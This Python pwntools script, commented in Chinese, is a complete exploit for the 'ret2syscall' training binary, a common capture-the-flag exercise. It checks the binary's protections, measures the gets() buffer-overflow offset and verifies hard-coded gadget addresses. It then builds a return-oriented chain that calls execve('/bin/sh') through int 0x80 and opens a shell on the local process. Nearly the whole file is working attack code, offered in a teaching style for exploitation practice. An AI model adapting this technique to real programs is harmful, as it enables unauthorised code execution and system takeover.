#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2syscall
==========================
目标: ./ret2syscall   (32 位静态链接 ELF, 开启 NX, 无 Canary, 无 PIE)

----
    python3 ret2syscall_exp.py
    python3 ret2syscall_exp.py --cmd "id"
"""
import argparse
import sys

from pwn import ELF, context, p32, process

from exp_common import finish, layout, measure_offset, show_checksec, step

context.log_level = "warn"

BIN = "./ret2syscall"
EXPECT_OFFSET = 112
POP_EAX_RET = 0x080BB196
POP_EDX_ECX_EBX_RET = 0x0806EB90
INT_0X80 = 0x08049421
BIN_SH = 0x080BE408
SYS_EXECVE = 0x0B


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2syscall exp")
    parser.add_argument("--cmd", help="拿到 shell 后自动执行的命令 (省略则进入交互)")
    args = parser.parse_args()

    elf = ELF(BIN, checksec=False)

    step(1, "检查保护机制")
    show_checksec(elf)
    print("-> 静态链接: 没有 PLT/GOT, 调不了 libc 的 system")
    print("-> NX 开启: 不能执行栈上代码, 只能用 ROP 拼系统调用")
    print("-> 无 PIE: gadget 和 \"/bin/sh\" 的地址固定")

    step(2, "定位漏洞并实测偏移")
    print("main 里 gets(&buf) 没有长度限制:")
    print("  0x08048e8f  lea  eax, [esp+0x1c]   ; buf")
    print("  0x08048e96  call gets@plt           ; 漏洞点")
    off = measure_offset(BIN) or EXPECT_OFFSET
    if off != EXPECT_OFFSET:
        print(f"! 实测偏移 {off} 与预期 {EXPECT_OFFSET} 不一致")
        return 2

    step(3, "收集利用要素: gadget 和 \"/bin/sh\"")
    checks = {
        POP_EAX_RET: (b"\x58\xc3", "pop eax ; ret"),
        POP_EDX_ECX_EBX_RET: (b"\x5a\x59\x5b\xc3", "pop edx ; pop ecx ; pop ebx ; ret"),
        INT_0X80: (b"\xcd\x80", "int 0x80"),
    }
    for addr, (code, desc) in checks.items():
        got = elf.read(addr, len(code))
        if got != code:
            print(f"! {addr:#x} 处应为 {code.hex()}, 实际 {got.hex()}")
            return 2
        print(f"  {addr:#x}: {desc}")
    if elf.read(BIN_SH, 8) != b"/bin/sh\x00":
        print(f"! {BIN_SH:#x} 处不是 \"/bin/sh\"")
        return 2
    print(f"  {BIN_SH:#x}: \"/bin/sh\" 字符串")
    print("-> 目标: execve(\"/bin/sh\", NULL, NULL), 系统调用号 0xb")

    step(4, "构造 payload")
    payload = b"A" * off
    payload += p32(POP_EAX_RET) + p32(SYS_EXECVE)
    payload += p32(POP_EDX_ECX_EBX_RET) + p32(0) + p32(0) + p32(BIN_SH)
    payload += p32(INT_0X80)
    layout(payload, off, [
        (0, off, "填充"),
        (off, 4, f"pop eax ; ret            ({POP_EAX_RET:#x})"),
        (off + 4, 4, "eax = 0xb  (execve)"),
        (off + 8, 4, f"pop edx ; ecx ; ebx      ({POP_EDX_ECX_EBX_RET:#x})"),
        (off + 12, 4, "edx = 0  (envp)"),
        (off + 16, 4, "ecx = 0  (argv)"),
        (off + 20, 4, f"ebx = \"/bin/sh\" ({BIN_SH:#x})"),
        (off + 24, 4, f"int 0x80                 ({INT_0X80:#x})"),
    ])

    step(5, "发送并验证")
    p = process(BIN)
    p.sendline(payload)
    return finish(p, args.cmd)


if __name__ == "__main__":
    sys.exit(main())
